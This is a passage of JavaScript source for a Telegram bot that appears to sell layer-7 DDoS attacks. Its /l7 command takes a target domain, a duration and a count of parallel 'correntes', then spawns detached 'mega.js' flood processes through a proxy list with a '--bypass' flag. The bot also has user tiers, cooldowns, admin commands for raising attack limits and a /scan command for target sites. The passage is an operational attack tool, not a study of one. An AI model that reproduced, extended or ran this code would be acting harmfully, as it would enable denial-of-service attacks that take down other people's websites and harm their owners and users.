    s += `${t.yourLimits}\n`;
    s += `${t.timeLabel}: <b>${u.time}s</b>\n`;
    s += `${t.corrLabel}: <b>${u.correntes}</b>\n\n`;
    s += `${t.commands}\n`;
    s += `<code>/l7 alvo.com 60 1</code>\n`;
    s += `<code>/scan alvo.com</code> — ${t.scanDesc}\n`;
    s += `<code>/st</code> — ${t.stDesc}\n`;
    if (adm) {
        s += `\n${t.admCommands}\n`;
        s += `<code>/tempo id time correntes</code>\n`;
        s += `<code>/blok site.com</code>\n`;
        s += `<code>/st</code>\n`;
    }
    s += `━━━━━━━━━━━━━━━━━━━━`;
    return s;
}

bot.command('menu', async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    const u = getUser(ctx.from.id);
    if (!u.lang) {
        return ctx.replyWithHTML(T.pt.askLang, Markup.inlineKeyboard([
            [Markup.button.callback('🇧🇷 Português', 'lang_pt')],
            [Markup.button.callback('🇺🇸 English', 'lang_en')]
        ]));
    }
    const t = tr(ctx.from.id);
    const ok = await usuarioNoGrupo(ctx, true);
    if (!ok) {
        return ctx.replyWithHTML(t.restricted(ctx.from.first_name || 'user'), Markup.inlineKeyboard([
            [Markup.button.url(t.joinGroup, GRUPO_LINK)],
            [Markup.button.callback(t.verify, 'verificar')]
        ]));
    }
    return ctx.replyWithHTML(menuTexto(ctx.from.id));
});

bot.action('verificar', async (ctx) => {
    try {
        const t = tr(ctx.from.id);
        const ok = await usuarioNoGrupo(ctx, true);
        if (ok) {
            await ctx.answerCbQuery(t.verified, { show_alert: true });
            try { await ctx.editMessageText(t.verified, { parse_mode: 'HTML' }); } catch {}
            try { await ctx.replyWithHTML(menuTexto(ctx.from.id)); } catch {}
        } else {
            await ctx.answerCbQuery(t.notInGroup, { show_alert: true });
        }
    } catch { await ctx.answerCbQuery('❌', { show_alert: true }); }
});

// ================= L7 =================
bot.command('l7', async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    const uid = ctx.from.id;
    const t = tr(uid);
    const u = getUser(uid);

    const ok = await usuarioNoGrupo(ctx, true);
    if (!ok) {
        return ctx.replyWithHTML(t.restricted(ctx.from.first_name || 'user'), Markup.inlineKeyboard([
            [Markup.button.url(t.joinGroup, GRUPO_LINK)],
            [Markup.button.callback(t.verify, 'verificar')]
        ]));
    }

    const args = ctx.message.text.split(/\s+/);
    if (args.length < 4) return ctx.replyWithHTML(t.usageL7);

    const alvo = args[1].trim();
    const tempo = parseInt(args[2]);
    const corr = parseInt(args[3]);

    if (!alvo || !/^[a-zA-Z0-9.\-:_\/]+$/.test(alvo)) return ctx.reply(t.invalidTarget);

    const alvoNorm = alvo.toLowerCase().replace(/^https?:\/\//, '').split('/')[0];
    if (blockDB.includes(alvoNorm)) return ctx.replyWithHTML(t.blocked(alvo));

    if (isNaN(tempo) || tempo < 1 || tempo > u.time) return ctx.replyWithHTML(t.invalidTime(1, u.time));
    if (isNaN(corr) || corr < 1 || corr > u.correntes) return ctx.replyWithHTML(t.invalidCorr(u.correntes));

    const isFree = u.time <= LIMITE_FREE_TIME && u.correntes <= LIMITE_FREE_CORRENTES;
    if (isFree && !isAdm(uid)) {
        const dt = Date.now() - (u.lastAttack || 0);
        if (dt < COOLDOWN_FREE) {
            const resta = Math.ceil((COOLDOWN_FREE - dt) / 1000);
            return ctx.replyWithHTML(t.cooldown(resta));
        }
    }

    const emUso = correntesEmUso(uid);
    if (emUso + corr > u.correntes) return ctx.replyWithHTML(t.busyCorr(emUso, u.correntes));

    if (!fs.existsSync('./mega.js')) return ctx.reply('❌ mega.js não encontrado.');
    if (!fs.existsSync('./proxy.txt')) fs.writeFileSync('./proxy.txt', '');

    const attackId = novoAttackId();
    const ip = await resolverIPExtremo(alvo);
    const msg = await ctx.replyWithHTML(t.starting(alvo, corr));

    const attack = {
        id: attackId, userId: uid, chatId: ctx.chat.id, msgId: msg.message_id,
        alvo, ip, tempo, correntesUsadas: corr, inicio: Date.now(),
        processes: [], parado: false, historico: [], timer: null, ultimaVerif: '',
    };

    for (let i = 0; i < corr; i++) {
        const cArgs = ['mega.js', alvo, tempo.toString(), '15', '5', 'proxy.txt', '--bypass'];
        console.log(`▶️ [${attackId}] node ${cArgs.join(' ')}`);
        const p = spawn('node', cArgs, { cwd: path.resolve('./'), stdio: 'ignore', detached: true });
        p.unref();
        attack.processes.push(p);
    }

    attacks.set(attackId, attack);
    if (!userAttacks.has(String(uid))) userAttacks.set(String(uid), new Set());
    userAttacks.get(String(uid)).add(attackId);

    u.lastAttack = Date.now(); saveUser(uid, u);

    attack.timer = setInterval(() => { painelAtaque(ctx, attackId).catch(() => {}); }, 3000);
    setTimeout(() => painelAtaque(ctx, attackId).catch(() => {}), 500);
});

bot.action(/^stop_(.+)$/, async (ctx) => {
    const attackId = ctx.match[1];
    const t = tr(ctx.from.id);
    const a = attacks.get(attackId);
    if (!a) return ctx.answerCbQuery(t.alreadyFinished);
    if (a.userId !== ctx.from.id && !isAdm(ctx.from.id)) return ctx.answerCbQuery(t.notYours, { show_alert: true });
    const corr = a.correntesUsadas;
    stopAttack(attackId);
    await ctx.answerCbQuery(t.stoppedTitle.replace(/<[^>]+>/g, ''));
    try {
        await ctx.editMessageText(
            `${t.stoppedTitle}\n${t.targetLabel} <code>${a.alvo}</code>\n${t.corrReleased} <b>${corr}</b>`,
            { parse_mode: 'HTML' }
        );
    } catch {}
});

// ================= SCAN (NOVO) =================
bot.command('scan', async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    const t = tr(ctx.from.id);
    const args = ctx.message.text.split(/\s+/);

    if (args.length < 2) return ctx.replyWithHTML(t.usageScan);

    const alvo = args[1].trim();
    const msgIni = await ctx.replyWithHTML(t.scanStarting(alvo));

    try {
        const resultado = await scanSite(alvo);
        // envia o resultado formatado
        // Telegrafo tem limite de 4096 chars, dividimos em blocos
        const MAX = 3800;
        for (let i = 0; i < resultado.length; i += MAX) {
            const chunk = resultado.slice(i, i + MAX);
            await ctx.replyWithHTML(chunk, { disable_web_page_preview: true }).catch(() => {
                return ctx.reply(chunk.replace(/<[^>]+>/g, ''), { disable_web_page_preview: true });
            });
        }
        // limpa a mensagem de "aguarde"
        try { await ctx.telegram.deleteMessage(ctx.chat.id, msgIni.message_id); } catch {}
    } catch (e) {
        try { await ctx.telegram.editMessageText(ctx.chat.id, msgIni.message_id, null, t.scanErr(e.message), { parse_mode: 'HTML' }); } catch {
            ctx.reply(t.scanErr(e.message));
        }
    }
});

// ================= /tempo (ADM) =================
bot.command('tempo', async (ctx) => {
    if (!isAdm(ctx.from.id)) return;
    const t = tr(ctx.from.id);
    const args = ctx.message.text.split(/\s+/);
    if (args.length < 4) return ctx.reply(t.admUsageTempo);
    const targetId = args[1].trim();
    const tempo = parseInt(args[2]);
    const corr = parseInt(args[3]);
    if (isNaN(tempo) || tempo < 1 || tempo > 3600) return ctx.reply(t.admInvalidTime);
    if (isNaN(corr) || corr < 1 || corr > 50) return ctx.reply(t.admInvalidCorr);

    const u = getUser(targetId);
    u.time = tempo; u.correntes = corr;
    saveUser(targetId, u);

    await ctx.replyWithHTML(
        `${t.admUserUpdated}\n\n${t.admIdLabel} <code>${targetId}</code>\n${t.timeLabel}: <b>${tempo}s</b>\n${t.corrLabel}: <b>${corr}</b>`
    );
});

// ================= /blok (ADM) =================
bot.command('blok', async (ctx) => {
    if (!isAdm(ctx.from.id)) return;
    const t = tr(ctx.from.id);
    const args = ctx.message.text.split(/\s+/);
    if (args.length < 2) return ctx.reply(t.admUsageBlok);
    const site = args[1].toLowerCase().replace(/^https?:\/\//, '').split('/')[0];
    if (!blockDB.includes(site)) { blockDB.push(site); saveJSON(DB_BLOCK, blockDB); }
    await ctx.replyWithHTML(t.admBlocked(site));
});

// ================= /st (ADM) =================
bot.command('st', async (ctx) => {
    if (ctx.chat.type !== 'private') return;
    if (!isAdm(ctx.from.id)) return;
    const t = tr(ctx.from.id);

    try {
        const cpus = os.cpus().length;
        const load = os.loadavg()[0];
        const cpuPct = Math.min(100, (load / cpus) * 100).toFixed(1);
        const totalMem = os.totalmem();
        const freeMem = os.freemem();
        const usedMem = totalMem - freeMem;
        const memPct = ((usedMem / totalMem) * 100).toFixed(1);

        exec("df -k / | tail -1 | awk '{print $2, $3, $4, $5}'", (err, stdout) => {
            let dT = 0, dU = 0, dP = 0;
            if (!err && stdout) {
                const parts = stdout.trim().split(/\s+/);
                if (parts.length >= 4) {
                    dT = parseInt(parts[0]) * 1024;
                    dU = parseInt(parts[1]) * 1024;
                    dP = parseInt(parts[3].replace('%', ''));
                }
            }
            const texto =
                `╔══════════════════════╗\n` +
                `   ${t.vpsTitle}\n` +
                `╚══════════════════════╝\n\n` +
                `${t.ram} — ${memPct}%\n` +
                `├ ${t.used} ${formatBytes(usedMem)} / ${formatBytes(totalMem)}\n` +
                `└ <code>${gerarBarra(memPct)}</code>\n\n` +
                `${t.cpu} — ${cpus} ${t.cores}\n` +
                `├ ${t.load} ${cpuPct}%\n` +
                `└ <code>${gerarBarra(cpuPct)}</code>\n\n` +
                `${t.disk} — ${dP}%\n` +
                `├ ${t.diskUsed} ${formatBytes(dU)} / ${formatBytes(dT)}\n` +
                `└ <code>${gerarBarra(dP)}</code>\n` +
                `━━━━━━━━━━━━━━━━━━━━`;
            ctx.replyWithHTML(texto).catch(() => {});
        });
    } catch (e) { ctx.reply(t.errGeneric(e.message)); }
});

// ================= SHUTDOWN =================
function pararTudo() { for (const id of Array.from(attacks.keys())) stopAttack(id); }
process.once('SIGINT', () => { pararTudo(); bot.stop('SIGINT'); });
process.once('SIGTERM', () => { pararTudo(); bot.stop('SIGTERM'); });

// ================= LAUNCH =================
bot.launch().then(() => {
    console.log('=======================================');
    console.log('🤖 BOT NUCLEAR ONLINE');
    console.log('ADM:', ADM_ID);
    console.log('Comandos: /start /menu /l7 /scan /st /tempo /blok');
    console.log('=======================================');
});
